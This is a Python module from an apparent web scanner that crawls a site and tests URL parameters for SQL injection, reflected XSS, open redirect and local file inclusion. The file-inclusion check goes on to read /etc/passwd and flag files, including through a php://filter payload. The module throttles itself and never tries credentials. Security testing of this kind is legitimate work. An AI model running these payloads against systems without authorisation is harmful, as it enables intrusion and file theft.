"""reconkit.checks - part of the reconkit package."""
import random
import re
import string
import urllib.parse

from .http import _get, _snippet, _with_param

SQL_ERRORS = [
    r"you have an error in your sql syntax", r"warning:\s*mysql", r"unclosed quotation mark",
    r"quoted string not properly terminated", r"pg_query\(\)", r"postgresql.*error",
    r"syntax error at or near", r"sqlite3\.operationalerror", r"sqlstate\[",
    r"ora-0\d{4}", r"odbc sql server driver", r"mysqlsyntaxerrorexception",
    r"sequelizedatabaseerror", r"microsoft ole db provider",
]

FILE_PARAMS = {"file", "path", "page", "doc", "document", "template", "include", "view", "dir",
               "download", "src", "load", "read", "lang", "filepath", "filename", "folder"}

REDIRECT_PARAMS = {"redirect", "next", "url", "return", "returnurl", "dest", "destination",
                   "target", "r", "u", "continue", "callback", "goto", "out", "link"}

CHECK_PARAMS = ["id", "page", "file", "path", "url", "redirect", "next", "view", "doc", "template",
                "include", "lang", "q", "s", "search", "name", "cat", "product", "item", "user",
                "cmd", "debug", "download", "dir", "src", "return", "target"]

FLAG_PATHS = ["/flag", "/flag.txt", "../../../../flag", "../../../../flag.txt",
              "php://filter/convert.base64-encode/resource=/flag.php", "../../../../flag.php"]

CHECK_MAX_PAIRS = 40
CRAWL_MAX_DEPTH = 3            # hard ceiling for --depth
CRAWL_MAX_PAGES = 120          # pages read while crawling, whatever --depth says

CHECK_MAX_WORKERS = 5

CHECK_TIMEOUT = 3.0

def discover_urls(base_urls, timeout, max_urls=12, depth=1, max_pages=CRAWL_MAX_PAGES):
    """Follow same-host links from the base pages, up to `depth` hops.

    depth=1 is the original behaviour: the base pages plus the pages they link
    to. depth=2 also reads those pages and picks up what they link to, and so on
    up to CRAWL_MAX_DEPTH. Same host only, query strings kept, duplicates
    dropped, and the crawl stops reading pages as soon as one answers
    403/429/503 (throttled or blocked).
    """
    hosts = {urllib.parse.urlsplit(u).netloc for u in base_urls}
    found = list(dict.fromkeys(base_urls))
    frontier = list(found)
    pages_read = 0
    hops = max(1, min(int(depth or 1), CRAWL_MAX_DEPTH))
    for _level in range(hops):
        if not frontier or len(found) >= max_urls or pages_read >= max_pages:
            break
        next_frontier = []
        for url in frontier:
            if len(found) >= max_urls or pages_read >= max_pages:
                break
            row = _get(url, timeout)
            pages_read += 1
            if row["error"] or not row["body"] or row["status"] in (403, 429, 503):
                continue
            for href in re.findall(r"""href\s*=\s*["']([^"']+)["']""", row["body"], re.I):
                href = href.strip()
                if not href or href.startswith(("#", "mailto:", "tel:", "javascript:")):
                    continue
                full = urllib.parse.urljoin(url, href)
                parts = urllib.parse.urlsplit(full)
                if parts.scheme not in ("http", "https") or parts.netloc not in hosts:
                    continue
                clean = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query, ""))
                if clean not in found:
                    found.append(clean)
                    next_frontier.append(clean)
                if len(found) >= max_urls:
                    break
        frontier = next_frontier
    return found

def _password_form(body):
    """The <form> tag that actually wraps the password input, or ""."""
    lowered = body.lower()
    index = lowered.find("password")
    if index < 0:
        return ""
    start = lowered.rfind("<form", 0, index)
    if start < 0:
        return ""
    end = lowered.find(">", start)
    if end < 0:
        return ""
    return " ".join(body[start:end + 1].split())

def check_target(url, param, timeout):
    """Run the read-only checks for one parameter and return findings."""
    found = []
    baseline = _get(_with_param(url, param, "reconkit"), timeout)
    if baseline["error"] or baseline["status"] in (403, 429, 503):
        return found, "blocked"

    # --- SQL injection, error based
    for payload in ("reconkit'", "reconkit'-- -", "reconkit\""):
        row = _get(_with_param(url, param, payload), timeout)
        if row["error"]:
            continue
        if row["status"] in (429, 503):
            return found, "throttled"
        lowered = row["body"].lower()
        for pattern in SQL_ERRORS:
            if re.search(pattern, lowered) and not re.search(pattern, baseline["body"].lower()):
                found.append({"type": "sqli", "url": url, "param": param, "payload": payload,
                              "evidence": _snippet(row["body"], pattern.strip("\\"), 80) or pattern,
                              "detail": "database error string appeared only after the quote"})
                break
        if found and found[-1]["type"] == "sqli":
            break

    # --- reflected XSS
    marker = "rkx" + "".join(random.choice(string.ascii_lowercase) for _ in range(8))
    payload = f'"><{marker}>'
    row = _get(_with_param(url, param, payload), timeout)
    if not row["error"] and row["status"] not in (429, 503):
        if f"<{marker}>" in row["body"] and f"<{marker}>" not in baseline["body"]:
            found.append({"type": "xss", "url": url, "param": param, "payload": payload,
                          "evidence": _snippet(row["body"], marker, 70),
                          "detail": "marker came back unencoded inside the page"})

    # --- local file inclusion
    if param.lower() in FILE_PARAMS:
        for payload in ("../../../../etc/passwd", "....//....//....//....//etc/passwd", "/etc/passwd"):
            row = _get(_with_param(url, param, payload), timeout)
            if row["error"]:
                continue
            if row["status"] in (429, 503):
                return found, "throttled"
            if re.search(r"root:[x*]?:0:0", row["body"]):
                found.append({"type": "lfi", "url": url, "param": param, "payload": payload,
                              "evidence": _snippet(row["body"], "root:", 90),
                              "detail": "/etc/passwd was returned by the server"})
                for flag_path in FLAG_PATHS:
                    hit = _get(_with_param(url, param, flag_path), timeout)
                    if hit["error"] or not hit["body"]:
                        continue
                    body = hit["body"]
                    if "convert.base64-encode" in flag_path:
                        try:
                            import base64
                            body = base64.b64decode(body.strip().split()[-1]).decode("utf-8", "replace")
                        except Exception:
                            continue
                    match = re.search(r"[A-Za-z0-9_]{2,}\{[^}]{4,}\}", body)
                    if match:
                        found.append({"type": "flag", "url": url, "param": param, "payload": flag_path,
                                      "evidence": match.group(0)[:200],
                                      "detail": f"flag-shaped string read from {flag_path}"})
                    elif "<?php" in body and flag_path.endswith(".php"):
                        found.append({"type": "flag", "url": url, "param": param, "payload": flag_path,
                                      "evidence": " ".join(body.split())[:200],
                                      "detail": f"source of {flag_path} was readable"})
                break

    # --- open redirect
    if param.lower() in REDIRECT_PARAMS:
        payload = "https://example.com/reconkit-redirect"
        row = _get(_with_param(url, param, payload), timeout)
        if not row["error"] and row["status"] in (301, 302, 303, 307, 308):
            if "example.com" in row["location"]:
                found.append({"type": "open-redirect", "url": url, "param": param, "payload": payload,
                              "evidence": f"{row['status']} Location: {row['location'][:120]}",
                              "detail": "the server redirected to a domain the caller supplied"})

    # --- login form (detected, never tried)
    if re.search(r"<input[^>]+type=[\"']?password", baseline["body"], re.I):
        form = _password_form(baseline["body"])
        found.append({"type": "login-form", "url": url, "param": "",
                      "payload": "",
                      "evidence": (form[:200] if form else "password input present"),
                      "detail": "login form found - no credentials were tried"})
    return found, ""

def run_checks(urls, params, timeout, threads, quiet=False, max_pairs=CHECK_MAX_PAIRS):
    """Pick the (url, param) pairs worth checking, then verify each one."""
    pairs = []
    for row in params or []:
        pairs.append((row["url"], row["param"]))
    for name in CHECK_PARAMS:
        for url in urls:
            pairs.append((url, name))
    pairs = list(dict.fromkeys(pairs))[:max_pairs]
    findings, notes, blocked = [], [], 0
    for url, param in pairs:
        rows, note = check_target(url, param, timeout)
        findings.extend(rows)
        if note == "throttled":
            notes.append("stopped on HTTP 429/503 during checks")
            break
        if note == "blocked":
            blocked += 1
            if blocked >= 5:
                notes.append("stopped: the host answered 403/429 to the first checks (blocked)")
                break
    unique, seen = [], set()
    for row in findings:
        key = (row["type"], row["url"], row["evidence"][:60] if row["type"] == "flag" else "")
        if key in seen:
            continue
        seen.add(key)
        unique.append(row)
    return unique, "; ".join(dict.fromkeys(notes)), len(pairs)
